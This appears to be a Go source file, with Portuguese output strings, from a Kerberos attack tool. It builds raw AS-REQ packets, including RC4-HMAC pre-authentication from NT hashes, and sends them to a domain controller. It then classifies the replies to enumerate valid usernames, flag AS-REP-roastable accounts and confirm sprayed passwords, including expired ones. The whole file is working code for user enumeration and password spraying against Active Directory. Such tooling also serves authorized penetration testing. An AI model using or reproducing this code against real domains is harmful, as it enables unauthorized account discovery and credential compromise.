package main

import (
	"context"
	"crypto/hmac"
	"crypto/md5"
	"crypto/rc4"
	"encoding/binary"
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"
)

const (
	errPrincipalUnknown = 6
	errClientRevoked    = 18
	errKeyExpired       = 23
	errPreauthFailed    = 24
	errPreauthRequired  = 25
	errWrongRealm       = 68
)

const (
	etypeRC4HMAC = 23
	ptEncTS      = 2
	ptPacReq     = 128
	msgTypeError = 30
	msgTypeASREP = 11
)

type krbResult struct {
	valid      bool
	exists     bool
	disabled   bool
	asrepRoast bool
	credOK     bool
	expired    bool
	errCode    int
	note       string
	networkErr error
}

func buildASREQ(user, realm string, ntHash []byte, nonce int, now time.Time) ([]byte, error) {
	realmU := strings.ToUpper(realm)

	cname := derSeq(
		ctx(0, derInt(1)),
		ctx(1, derSeq(derGeneralString(user))),
	)
	sname := derSeq(
		ctx(0, derInt(2)),
		ctx(1, derSeq(derGeneralString("krbtgt"), derGeneralString(realmU))),
	)

	kdcOptions := derBitString([]byte{0x40, 0x81, 0x00, 0x10})

	till := derGenTime(now.Add(24*time.Hour).UTC().Format("20060102150405") + "Z")

	reqBody := derSeq(
		ctx(0, kdcOptions),
		ctx(1, cname),
		ctx(2, derGeneralString(realmU)),
		ctx(3, sname),
		ctx(5, till),
		ctx(7, derInt(nonce)),
		ctx(8, derSeq(derInt(etypeRC4HMAC))),
	)

	var padatas [][]byte
	if ntHash != nil {
		cipher, err := rc4HMACEncrypt(ntHash, 1, encTimestamp(now))
		if err != nil {
			return nil, err
		}
		encData := derSeq(
			ctx(0, derInt(etypeRC4HMAC)),
			ctx(2, derOctet(cipher)),
		)
		padatas = append(padatas, derSeq(
			ctx(1, derInt(ptEncTS)),
			ctx(2, derOctet(encData)),
		))
	}
	pacReq := derSeq(ctx(0, tlv(0x01, []byte{0xff})))
	padatas = append(padatas, derSeq(
		ctx(1, derInt(ptPacReq)),
		ctx(2, derOctet(pacReq)),
	))

	var padataSeq []byte
	for _, p := range padatas {
		padataSeq = append(padataSeq, p...)
	}

	kdcReq := derSeq(
		ctx(1, derInt(5)),
		ctx(2, derInt(10)),
		ctx(3, tlv(tagSequence, padataSeq)),
		ctx(4, reqBody),
	)
	return app(10, kdcReq), nil
}

func encTimestamp(now time.Time) []byte {
	ts := derGenTime(now.UTC().Format("20060102150405") + "Z")
	usec := derInt(now.Nanosecond() / 1000 % 1000000)
	return derSeq(ctx(0, ts), ctx(1, usec))
}

func rc4HMACEncrypt(key []byte, usage int, plaintext []byte) ([]byte, error) {
	confounder, err := randBytes(8)
	if err != nil {
		return nil, err
	}
	return rc4HMACEncryptC(key, usage, plaintext, confounder)
}

func rc4HMACEncryptC(key []byte, usage int, plaintext, confounder []byte) ([]byte, error) {
	usageLE := make([]byte, 4)
	binary.LittleEndian.PutUint32(usageLE, uint32(mapUsage(usage)))

	ki := hmacMD5(key, usageLE)
	data := append(append([]byte{}, confounder...), plaintext...)
	cksum := hmacMD5(ki, data)
	ke := hmacMD5(ki, cksum)
	c, err := rc4.NewCipher(ke)
	if err != nil {
		return nil, err
	}
	enc := make([]byte, len(data))
	c.XORKeyStream(enc, data)
	return append(cksum, enc...), nil
}

func mapUsage(u int) int {
	switch u {
	case 3, 9:
		return 8
	case 23:
		return 13
	}
	return u
}

func hmacMD5(key, data []byte) []byte {
	h := hmac.New(md5.New, key)
	h.Write(data)
	return h.Sum(nil)
}

func sendReceive(ctx context.Context, kdc string, msg []byte, timeout time.Duration) ([]byte, error) {
	if !strings.Contains(kdc, ":") {
		kdc += ":88"
	}
	d := net.Dialer{Timeout: timeout}
	if uc, err := d.DialContext(ctx, "udp", kdc); err == nil {
		uc.SetDeadline(time.Now().Add(timeout))
		if _, err := uc.Write(msg); err == nil {
			buf := make([]byte, 65535)
			if n, err := uc.Read(buf); err == nil && n > 0 {
				uc.Close()
				if !responseTooBig(buf[:n]) {
					return buf[:n], nil
				}
			}
		}
		uc.Close()
	}
	tc, err := d.DialContext(ctx, "tcp", kdc)
	if err != nil {
		return nil, err
	}
	defer tc.Close()
	tc.SetDeadline(time.Now().Add(timeout))
	framed := append(binary.BigEndian.AppendUint32(nil, uint32(len(msg))), msg...)
	if _, err := tc.Write(framed); err != nil {
		return nil, err
	}
	var lenb [4]byte
	if _, err := readFull(tc, lenb[:]); err != nil {
		return nil, err
	}
	n := binary.BigEndian.Uint32(lenb[:])
	if n == 0 || n > 10<<20 {
		return nil, fmt.Errorf("tamanho de resposta TCP inválido: %d", n)
	}
	out := make([]byte, n)
	if _, err := readFull(tc, out); err != nil {
		return nil, err
	}
	return out, nil
}

func readFull(c net.Conn, b []byte) (int, error) {
	total := 0
	for total < len(b) {
		n, err := c.Read(b[total:])
		if n > 0 {
			total += n
		}
		if err != nil {
			return total, err
		}
	}
	return total, nil
}

func responseTooBig(resp []byte) bool {
	code, ok := parseErrorCode(resp)
	return ok && code == 52
}

func parseErrorCode(resp []byte) (int, bool) {
	root, _, err := parseTLV(resp, 0)
	if err != nil {
		return 0, false
	}
	if root.class != 1 {
		return 0, false
	}
	if root.num != msgTypeError {
		return 0, false
	}
	kids, err := root.children()
	if err != nil || len(kids) == 0 {
		return 0, false
	}
	seq := kids[0]
	if seq.tag != tagSequence {
		seq = root
	}
	node, ok := findContextChild(seq, 6)
	if !ok {
		return 0, false
	}
	inner, _, err := parseTLV(node.content, 0)
	if err != nil {
		return 0, false
	}
	return inner.asInt(), true
}

func isASREP(resp []byte) bool {
	root, _, err := parseTLV(resp, 0)
	if err != nil {
		return false
	}
	return root.class == 1 && root.num == msgTypeASREP
}

func classifyEnum(resp []byte, netErr error) krbResult {
	if netErr != nil {
		return krbResult{networkErr: netErr}
	}
	if isASREP(resp) {
		return krbResult{valid: true, exists: true, asrepRoast: true, note: "ASREP_ROASTABLE"}
	}
	code, ok := parseErrorCode(resp)
	if !ok {
		return krbResult{note: "resposta não reconhecida"}
	}
	switch code {
	case errPreauthRequired, errKeyExpired:
		return krbResult{valid: true, exists: true, errCode: code, note: "VALID"}
	case errClientRevoked:
		return krbResult{valid: true, exists: true, disabled: true, errCode: code, note: "VALID_DISABLED"}
	case errPrincipalUnknown, errWrongRealm:
		return krbResult{errCode: code}
	default:
		return krbResult{errCode: code, note: "ERR:" + errName(code)}
	}
}

func classifySpray(resp []byte, netErr error) krbResult {
	if netErr != nil {
		return krbResult{networkErr: netErr}
	}
	if isASREP(resp) {
		return krbResult{valid: true, exists: true, credOK: true, note: "SENHA VÁLIDA"}
	}
	code, ok := parseErrorCode(resp)
	if !ok {
		return krbResult{note: "resposta não reconhecida"}
	}
	switch code {
	case errKeyExpired:
		return krbResult{valid: true, exists: true, credOK: true, expired: true, errCode: code,
			note: "SENHA CORRETA, EXPIRADA"}
	case errPreauthFailed:
		return krbResult{exists: true, errCode: code}
	case errClientRevoked:
		return krbResult{exists: true, disabled: true, errCode: code}
	case errPrincipalUnknown:
		return krbResult{errCode: code}
	default:
		return krbResult{errCode: code, note: "ERR:" + errName(code)}
	}
}

func errName(code int) string {
	switch code {
	case errPrincipalUnknown:
		return "C_PRINCIPAL_UNKNOWN"
	case errClientRevoked:
		return "CLIENT_REVOKED"
	case errKeyExpired:
		return "KEY_EXPIRED"
	case errPreauthFailed:
		return "PREAUTH_FAILED"
	case errPreauthRequired:
		return "PREAUTH_REQUIRED"
	case errWrongRealm:
		return "WRONG_REALM"
	}
	return "KDC_ERR_" + strconv.Itoa(code)
}
